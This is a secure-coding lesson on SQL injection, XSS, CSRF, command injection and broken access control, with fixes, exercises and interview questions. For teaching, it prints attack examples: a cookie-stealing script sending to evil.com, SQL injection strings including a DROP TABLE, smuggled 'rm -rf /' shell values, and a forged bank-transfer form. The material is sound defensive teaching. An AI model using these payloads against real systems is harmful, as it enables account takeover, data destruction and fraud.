# Web Vulnerabilities & Secure Coding — Stopping the Attacks Crypto Can't

> **Deep-dive 03 of Module 20 ([Security](./01%20-%20Security.md)).** Lesson 01 introduced the OWASP Top 10; lesson 02 covered crypto. Here we go deep on the most common application-level attacks and the secure-coding practices that stop them — the bugs that cause most real breaches. Prerequisites: Module 20 lessons 01–02, Module 15 (SQL injection), Module 14 (HTTP/cookies), Module 5 (the stack, for overflows).

---

# 1. Definition

### What are web vulnerabilities and secure coding?

- **Web vulnerabilities** are flaws in application logic that attackers exploit — most famously the **OWASP Top 10** (injection, broken access control, XSS, etc.). Unlike crypto weaknesses (lesson 02), these are ordinary *code* bugs: trusting user input, missing authorization checks, leaking data.
- **Secure coding** is the set of practices that prevent them: validate input, parameterize queries, enforce authorization, escape output, apply least privilege, and manage secrets.

> **Recall (lesson 01):** the OWASP Top 10 — broken access control (#1), injection, cryptographic failures, XSS, CSRF, security misconfiguration, vulnerable dependencies. The unifying principle: **never mix untrusted data with code**, and **never trust the client**. This lesson opens the top attacks and defenses.

> **New words:**
> - **Injection:** untrusted input is interpreted as *code* (SQL, shell, HTML) instead of *data*.
> - **XSS (Cross-Site Scripting):** injecting malicious JavaScript that runs in other users' browsers.
> - **CSRF (Cross-Site Request Forgery):** tricking a logged-in user's browser into making an unwanted request.
> - **Broken access control:** users doing things they shouldn't be authorized to do.

### Why do these matter more than crypto flaws?

**Most breaches are application bugs, not broken crypto.** Attackers rarely break AES; they exploit a string-built SQL query, a missing permission check, or an unescaped comment field. These are *your* code's responsibility — a single such bug can leak millions of records or grant admin access, regardless of how strong your encryption is (lesson 02). Perfect crypto can't save an app that trusts user input.

> **Why a Software Engineer needs this:** every engineer writes code that handles untrusted input, credentials, and sensitive data. These vulnerabilities are the most common, most damaging, and most preventable — and they're heavily scrutinized in code review and interviews. Secure coding is a baseline professional responsibility, not a specialist's job (lesson 01).

---

# 2. Real-world Analogy

### The "restaurant with a suggestion box that gets executed" analogy

Imagine a restaurant where the kitchen **runs whatever's written on a customer's order slip as an instruction** — no checks:
- **Injection:** a customer writes "Table 5's meal; ALSO give me the safe combination" and the kitchen *does it* — because it treated the customer's writing as trusted commands (untrusted **data** became **code**). Fix: the kitchen must treat the slip as *data* (a food order), never as instructions.
- **Broken access control:** a customer walks into the kitchen and takes cash because *nobody checked whether they were allowed* — the door was unlocked (missing authorization). Fix: check credentials at *every* door, on the server side (not "the menu didn't offer that option" — attackers ignore the menu).
- **XSS:** a customer leaves a "review" that, when the *next* customer reads it, hypnotizes them into handing over their wallet — a malicious note that harms *other* patrons. Fix: neutralize (escape) reviews before displaying them.
- **Trusting the client:** the restaurant lets customers write their own bill total. Attackers write "$0." Fix: the *server* computes the bill; never trust customer-supplied values.

The through-line: **treat everything customers give you as untrusted data, check permissions at every door on your side, and neutralize anything before showing it to others.**

---

# 3. Internal Working

### Injection (the classic — SQL injection, Module 15)

Untrusted input is concatenated into a command, so the input becomes *executable code*:
```
   ❌ query = "SELECT * FROM users WHERE name = '" + user_input + "'"
   Attacker enters:  ' OR '1'='1     → query becomes  ... WHERE name = '' OR '1'='1'  (always true → dumps all rows)
   Attacker enters:  '; DROP TABLE users; --   → executes a second, destructive command
   → The DB can't tell the injected code from the intended query — the code/data boundary was broken.
```
**The fix — parameterized queries (Module 15):** send the query and data *separately* so input is always **data**, never code:
```
   ✅ cursor.execute("SELECT * FROM users WHERE name = ?", (user_input,))
   → The driver treats user_input as a literal value; injected SQL is harmless text.
```
> The **same principle** stops **command injection** (`os.system("ping " + user_input)` → use `subprocess.run([...], shell=False)`) and **XSS** (below): **never mix untrusted data with code/markup.**

### XSS — Cross-Site Scripting (injecting code into the browser)

If a site displays user input without escaping, an attacker injects a `<script>` that runs in *other users'* browsers:
```
   Attacker posts a comment:  <script>fetch('http://evil.com?c='+document.cookie)</script>
   → Every visitor who views the comment runs it → their session COOKIE is stolen → account takeover.
   Fixes:
   • ESCAPE output: turn < into &lt;, > into &gt; so it renders as TEXT, not code (frameworks auto-escape).
   • Content-Security-Policy (CSP): a header restricting which scripts can run.
   • HttpOnly cookies: JS can't read them → limits cookie theft even if XSS occurs.
   → Same rule: untrusted data (the comment) must not become executable code (a script).
```

### CSRF — Cross-Site Request Forgery (abusing the user's session)

An attacker tricks a logged-in user's browser into making a request the user didn't intend, using the user's cookies:
```
   The victim is logged into bank.com. They visit evil.com, which auto-submits:
     <form action="https://bank.com/transfer" method="POST"> ...amount=1000&to=attacker... </form>
   → The browser AUTOMATICALLY includes the victim's bank.com cookies → the transfer looks legitimate.
   Fixes:
   • CSRF TOKENS: a secret, per-session token in each form that evil.com can't know/read.
   • SameSite cookies: don't send cookies on cross-site requests (a strong modern default).
   → Exploits the browser's automatic cookie-sending on cross-site requests (Module 14).
```

### Broken access control (OWASP #1) — authorization failures

Authentication (who you are) ≠ authorization (what you may do). Failing to check *permissions* on each action:
```
   ❌ GET /api/orders/1005  → returns order 1005 to ANY logged-in user (no ownership check)
      Attacker changes the ID (1006, 1007...) → reads OTHER users' orders (IDOR — Insecure Direct Object Reference).
   ❌ Hiding an "Admin" button in the UI but not checking permission on the server → attacker calls the
      admin API directly.
   Fix: CHECK AUTHORIZATION on the SERVER for EVERY request ("does THIS user own/may access THIS resource?").
   → Client-side hiding is not security (attackers bypass the UI — Section 4).
```

### The two unifying secure-coding principles

```
   1. NEVER MIX UNTRUSTED DATA WITH CODE → parameterize (SQL), escape (HTML/XSS), avoid shells
      (command injection). Enforce the code/data boundary everywhere.
   2. NEVER TRUST THE CLIENT → validate ALL input and enforce authorization on the SERVER; client-side
      checks are for UX only (attackers use curl/scripts, bypassing your JS entirely).
   → Almost every OWASP vulnerability is a violation of one of these two principles.
```

---

# 4. Step-by-Step Explanation

### Step 1 — Validate input (treat everything as hostile)

```
   • Validate on the SERVER (client checks are bypassable — Section 3).
   • Prefer ALLOWLISTS (accept only known-good) over denylists (blocking known-bad misses cases).
   • Validate type, length, format, range (e.g., username = ^[A-Za-z0-9_]{3,20}$).
   • Reject or safely handle anything unexpected. Input validation is the first line of defense.
```

### Step 2 — Parameterize queries & avoid dangerous sinks (injection defense — Module 15)

```
   • SQL: ALWAYS use parameterized queries / prepared statements — NEVER string-build SQL (Module 15).
   • Shell: avoid shells; use subprocess with an argument LIST (shell=False), never string concatenation.
   • Never pass untrusted input to eval/exec, template engines without escaping, or deserializers.
   → Enforce the code/data boundary at every "sink" where data could be interpreted as code.
```

### Step 3 — Escape output & set security headers (XSS defense)

```
   • ESCAPE all user data when rendering HTML/JS (frameworks like Jinja2/React auto-escape by default).
   • Set a Content-Security-Policy header to restrict script sources.
   • Mark session cookies HttpOnly (JS can't read them) and Secure (HTTPS only) — Module 14.
   → Untrusted data is displayed as inert TEXT, never executed as script.
```

### Step 4 — Enforce authorization server-side (broken-access-control defense)

```
   • On EVERY request, check: is this user authenticated AND authorized for THIS specific resource?
   • Don't rely on hidden UI, obscure URLs, or client-side role checks (attackers bypass all of these).
   • Use "deny by default"; apply LEAST PRIVILEGE (lesson 01) — grant the minimum access needed.
   → Authorization is a server responsibility, checked per action, not per screen.
```

### Step 5 — Manage secrets, dependencies, and configuration

```
   • SECRETS: never hardcode keys/passwords in code/commits (they leak via repos — lesson 01/02); use
     environment variables / a secrets manager.
   • DEPENDENCIES: keep libraries updated — known vulnerabilities in old versions are a top attack vector
     (supply-chain risk). Scan with tools (e.g., dependabot).
   • CONFIGURATION: no default passwords, minimal exposed ports, disable verbose error messages (they
     leak internals to attackers), enforce HTTPS (Module 14). "Security misconfiguration" is common.
```

### Step 6 — Defense in depth + the memory-safety class (Module 5)

```
   DEFENSE IN DEPTH: layer controls so one failure isn't catastrophic (e.g., even if SQL injection got
   through, a least-privileged DB user can't DROP tables — lesson 01). Assume any single layer can fail.
   MEMORY-SAFETY attacks (C/C++ — Module 5 lesson 03): buffer overflows overwrite the return address to
   run attacker code; use-after-free hijacks freed memory. Defenses: memory-safe languages (Rust/Python/
   Java), ASLR/NX/stack canaries. (Also Spectre — Module 6.)
   → Combine input validation, parameterization, escaping, authorization, least privilege, secrets/dep
     hygiene, and memory safety — no single control is enough.
```

---

# 5. Visual Diagrams

### The code/data boundary (injection defense)

```
   ❌ string-building:  [ SELECT ... WHERE name = ' | USER INPUT becomes CODE | ' ]  → injection
   ✅ parameterized:    [ SELECT ... WHERE name = ? ]  +  (USER INPUT stays DATA)     → safe
   Same idea for XSS (escape → data, not <script>) and command injection (arg list, not a shell string).
```

### XSS stealing a session cookie

```
   attacker posts:  <script>send(document.cookie)</script>
   victim views the page → their browser RUNS it → session cookie sent to attacker → account takeover
   fix: ESCAPE the comment (renders as text) + HttpOnly cookie (JS can't read it) + CSP
```

### CSRF abusing automatic cookies

```
   victim logged into bank.com → visits evil.com → evil.com auto-submits a form to bank.com
   browser AUTO-INCLUDES bank.com cookies → request looks legit → unwanted action
   fix: CSRF token (evil.com can't know it) + SameSite cookies (not sent cross-site)
```

---

# 6. Examples

**SQL injection (Module 15):** entering `' OR '1'='1` into a login bypasses authentication if the query is string-built; parameterized queries make the input a harmless literal (Section 3, Step 2). Real breaches (millions of records) trace to this.

**Stored XSS:** a comment field that renders `<script>` lets an attacker steal every viewer's session cookie (Section 3). Escaping output + HttpOnly cookies + CSP stop it (Step 3).

**IDOR (broken access control):** an API `GET /invoices/1005` that doesn't check ownership lets a user enumerate IDs to read others' invoices (Section 3, Step 4) — OWASP's #1 category.

**Least privilege limiting blast radius (Step 6):** even if SQL injection occurs, a DB account with only `SELECT`/`INSERT` on specific tables can't `DROP` tables or read other databases — defense in depth contained the damage (lesson 01).

---

# 7. Programming Connection

### Prevent SQL injection — parameterized queries (Module 15)
```python
# ❌ NEVER build SQL with string formatting/f-strings
cur.execute(f"SELECT * FROM users WHERE email = '{email}'")     # injection!
# ✅ parameterized — input is always treated as DATA
cur.execute("SELECT * FROM users WHERE email = ?", (email,))
```

### Prevent command injection (avoid the shell)
```python
import subprocess
# ❌ os.system("ping " + host)  → input like "; rm -rf /" runs as a shell command
# ✅ argument list, no shell → input can't inject commands
subprocess.run(["ping", "-c", "1", host], shell=False, check=True)
```

### Prevent XSS — escape output + validate input
```python
from html import escape
import re
def valid_username(u):                          # allowlist validation (Step 1)
    return bool(re.fullmatch(r"[A-Za-z0-9_]{3,20}", u))
safe_html = escape(user_comment)                # < becomes &lt; → rendered as text, not script
# (Frameworks like Jinja2/React auto-escape by default — prefer them.)
```

### Enforce authorization server-side (broken-access-control defense — Step 4)
```python
def get_order(order_id, current_user):
    order = db.get_order(order_id)
    if order.owner_id != current_user.id and not current_user.is_admin:
        raise PermissionError("403 Forbidden")   # ✅ check ownership on the SERVER, every request
    return order
# ❌ relying on the UI to hide the button, or an obscure URL, is NOT security
```

### Secrets from environment, not code (Step 5)
```python
import os
API_KEY = os.environ["API_KEY"]        # ✅ from env/secret manager, not a hardcoded literal (lesson 02)
# ❌ API_KEY = "sk_live_abc123"  → leaks via the repo forever
```

> **Unifying idea:** almost every web vulnerability violates one of two rules — **never mix untrusted data with code** (parameterize/escape → injection & XSS) or **never trust the client** (validate + authorize server-side → broken access control, tampering). Layer these with least privilege, secrets/dependency hygiene, and memory safety (defense in depth). Crypto (lesson 02) can't fix these — secure *code* does.

---

# 8. Representation

Insecure vs secure handling of untrusted input across attack types:
```
   SQL:   ❌ "...WHERE name='" + input + "'"     ✅ "...WHERE name=?", (input,)          [parameterize]
   Shell: ❌ os.system("ping " + host)           ✅ subprocess.run(["ping", host])        [arg list]
   HTML:  ❌ page += "<div>" + comment + "</div>" ✅ page += "<div>" + escape(comment)     [escape output]
   AuthZ: ❌ if user.logged_in: return resource   ✅ if user.owns(resource): return it      [check ownership]
   Client:❌ trust client-sent price/role         ✅ compute/verify on the server            [never trust client]
   Secret:❌ KEY = "hardcoded"                     ✅ KEY = os.environ["KEY"]                 [secrets manager]
   → Each fix enforces "data ≠ code" and/or "don't trust the client" (Section 3).
```

---

# 9. Common Misconceptions

**❌ "Strong encryption (lesson 02) makes my app secure."**
✅ Crypto protects data in transit/at rest, but **most breaches are application bugs** — injection, broken access control, XSS. Perfect crypto can't save an app that trusts user input (Section 1).

**❌ "Client-side validation is enough."**
✅ Attackers bypass the client entirely (curl, scripts, proxies). **Always validate and authorize on the server** — client checks are only for UX (Step 1/4).

**❌ "SQL injection is old/rare now."**
✅ It's still rampant wherever queries are string-built, and remains a top breach cause. **Parameterized queries** prevent it — a discipline you must *always* follow (Module 15, Step 2).

**❌ "A logged-in user is a trusted user."**
✅ **Authentication ≠ authorization.** You must check *permissions* on every action (broken access control is OWASP #1). A valid login doesn't mean access to *this* resource (Section 3, Step 4).

**❌ "Hiding the admin button / using an obscure URL secures it."**
✅ Security by obscurity fails — attackers call APIs directly. Enforce authorization **server-side** on every request; hidden UI is not a control (Step 4).

**❌ "One security control is enough."**
✅ Use **defense in depth**: assume any layer can fail (input validation + parameterization + escaping + authorization + least privilege + memory safety). Least privilege limits the blast radius even if another control fails (Step 6, lesson 01).

---

# 10. Frequently Asked Interview Questions

**Beginner**
1. What is SQL injection and how do you prevent it? (Module 15.)
2. What is XSS and how do you defend against it?
3. Authentication vs authorization — the difference. (Lesson 01.)

**Intermediate**
4. What is broken access control (IDOR), and why is it OWASP #1?
5. What is CSRF, and how do CSRF tokens / SameSite cookies stop it?
6. Why must validation and authorization happen on the server, not the client?

**Advanced**
7. What is the unifying principle behind injection and XSS defenses? ("Data ≠ code.")
8. What is least privilege / defense in depth, and how do they limit breach impact? (Lesson 01.)
9. How do memory-safety attacks (buffer overflow) work and how are they mitigated? (Module 5.)
10. Why do most breaches come from app bugs rather than broken crypto? (Lesson 02.)

---

# 11. Practice Questions

**Conceptual**
1. State the two unifying secure-coding principles and map three OWASP vulns to them.
2. Why can't strong crypto (lesson 02) prevent injection or broken access control?

**Identify the vulnerability + fix**
3. `cur.execute("SELECT * FROM users WHERE name='" + name + "'")` — attack and fix?
4. A profile page renders `"Hi, " + username` as raw HTML — attack and fix?
5. `GET /api/orders/{id}` returns any order to any logged-in user — attack and fix?
6. `os.system("convert " + filename + " out.png")` — attack and fix?

**Reasoning**
7. Why is an allowlist better than a denylist for input validation?

*(Answers at bottom.)*

---

# 12. Mini Exercises (by hand)

1. Rewrite a string-built SQL query as a parameterized one.
2. Show how `<script>` in a comment steals a cookie, and give two defenses.
3. Explain an IDOR attack on `/invoices/{id}` and the server-side fix.
4. List the two unifying principles and classify SQLi, XSS, CSRF, and broken access control under them.

---

# 13. Programming Exercises (Python)

**1 — Safe vs unsafe SQL (demonstrate the difference — Module 15):**
```python
import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE users(name TEXT, pw TEXT)")
db.execute("INSERT INTO users VALUES ('admin','x')")
evil = "' OR '1'='1"
# ❌ unsafe (would return ALL rows): f"SELECT * FROM users WHERE name = '{evil}'"
# ✅ safe: parameterized — 'evil' is a literal → matches nothing
print(list(db.execute("SELECT * FROM users WHERE name = ?", (evil,))))   # []
```

**2 — Input validation (allowlist) + output escaping:**
```python
import re
from html import escape
def valid(u): return bool(re.fullmatch(r"[A-Za-z0-9_]{3,20}", u))
print(valid("aditya_1"), valid("bad';DROP--"))   # True False
print(escape("<script>alert(1)</script>"))         # &lt;script&gt;... (inert text)
```

**3 — Server-side authorization check:**
```python
class User: 
    def __init__(self, id, admin=False): self.id, self.is_admin = id, admin
def view_order(order, user):
    if order["owner"] != user.id and not user.is_admin:
        raise PermissionError("403")   # ✅ ownership check on the server (every request)
    return order
order = {"id": 1005, "owner": 7}
print(view_order(order, User(7)))       # ok (owner)
try: view_order(order, User(9))          # ❌ 403 for a non-owner (prevents IDOR)
except PermissionError as e: print(e)
```

---

# 14. Debugging Exercises (conceptual)

**1 — SQL injection via string formatting:**
```python
cur.execute("SELECT * FROM u WHERE id = %s" % user_id)     # ❌ % formatting → injection
cur.execute("SELECT * FROM u WHERE id = %s", (user_id,))   # ✅ parameterized
```

**2 — Trusting a client-sent value (price tampering):**
```python
# ❌ order total comes from the client → attacker sends total=0
total = request.json["total"]
# ✅ compute the total on the SERVER from trusted data
total = sum(item.price * item.qty for item in server_side_cart)
```

**3 — Missing authorization (IDOR):**
```python
# ❌ returns any record by ID without an ownership check
def get_doc(doc_id, user): return db.get(doc_id)
# ✅ verify the user may access THIS resource (Step 4)
def get_doc(doc_id, user):
    doc = db.get(doc_id)
    if doc.owner != user.id: raise PermissionError("403")
    return doc
```

**4 — Disabling escaping / using innerHTML with user data (XSS):**
```javascript
element.innerHTML = userComment;        // ❌ runs any <script> in the comment (XSS)
element.textContent = userComment;      // ✅ renders as inert text (or use a framework's auto-escape)
```

---

# 15. Summary

- **Web vulnerabilities** (OWASP Top 10) are application-logic bugs — the cause of **most real breaches**, and *your code's* responsibility (crypto can't fix them — lesson 02).
- **Injection** (SQL/command) treats untrusted input as **code** → fix with **parameterized queries** (Module 15) and argument lists (no shell). **XSS** injects scripts into others' browsers → fix by **escaping output**, CSP, and HttpOnly cookies. **CSRF** abuses automatic cookie-sending → fix with **CSRF tokens / SameSite cookies**. **Broken access control** (IDOR) is missing authorization → fix by **checking permissions server-side on every request**.
- Two unifying principles: **never mix untrusted data with code** (parameterize/escape) and **never trust the client** (validate + authorize on the server; client checks are UX-only).
- Round it out with **least privilege**, **defense in depth**, **secrets management** (no hardcoding — lesson 02), **dependency updates**, safe **configuration**, and **memory safety** (Module 5) — no single control is enough.

---

# 16. Key Takeaways

1. **Most breaches are app bugs, not broken crypto** — secure coding is a baseline responsibility (lesson 01/02).
2. **Never mix untrusted data with code** — parameterize SQL, escape HTML, avoid shells; this one rule stops injection *and* XSS.
3. **Never trust the client** — validate input and enforce authorization on the *server*; client-side checks are bypassable.
4. **Broken access control is OWASP #1** — check ownership/permissions on every request; auth ≠ authz; hidden UI isn't security.
5. **Defense in depth + least privilege** limit the blast radius when a control fails — layer input validation, parameterization, escaping, authorization, secrets/dependency hygiene, and memory safety (Module 5).

---

# 17. Next Deep-Dive Connection

🎉 **Module 20 is now deep** — you understand the math that secures data (cryptography, lesson 02) and the coding practices that stop the application attacks crypto can't (this lesson). Security threads through every layer you've built.

The final piece: all these secured, distributed, scalable systems must actually **run somewhere** — deployed and operated in the cloud, with containers, orchestration, and automation.

Next: **Module 21 — [Cloud Fundamentals](../21%20-%20Cloud%20Fundamentals/)** deep-dives (containers & Kubernetes in depth; CI/CD, IaC & cloud-native operations) — the **final module** of the deep-dive expansion, where everything (OS, networking, databases, distributed systems, security) becomes running production infrastructure.

> **Cryptography + secure coding (Module 20) protect systems; the cloud (Module 21) runs them.** One module from completing the entire 21-module deep-dive expansion — the finish line.

---

## Answers to Section 11
- **Q3:** SQL injection — `' OR '1'='1` (auth bypass / dump all rows) or `'; DROP TABLE users; --` (destruction). Fix: **parameterized query** `execute("...WHERE name=?", (name,))` (Module 15).
- **Q4:** **XSS** — a username of `<script>...</script>` executes in viewers' browsers (cookie theft). Fix: **escape output** (`escape(username)`) + HttpOnly cookies + CSP.
- **Q5:** **IDOR / broken access control** — a user changes `{id}` to read others' orders. Fix: **check ownership on the server** (`if order.owner != user.id: 403`) on every request (Step 4).
- **Q6:** **Command injection** — a filename like `x.png; rm -rf /` runs shell commands. Fix: use `subprocess.run(["convert", filename, "out.png"], shell=False)` (arg list, no shell — Step 2).
- **Q7:** An **allowlist** accepts only known-good input, so novel/unexpected attacks are rejected by default; a **denylist** blocks known-bad patterns and inevitably misses new ones (and encoding tricks). Allowlisting fails safe (Step 1).
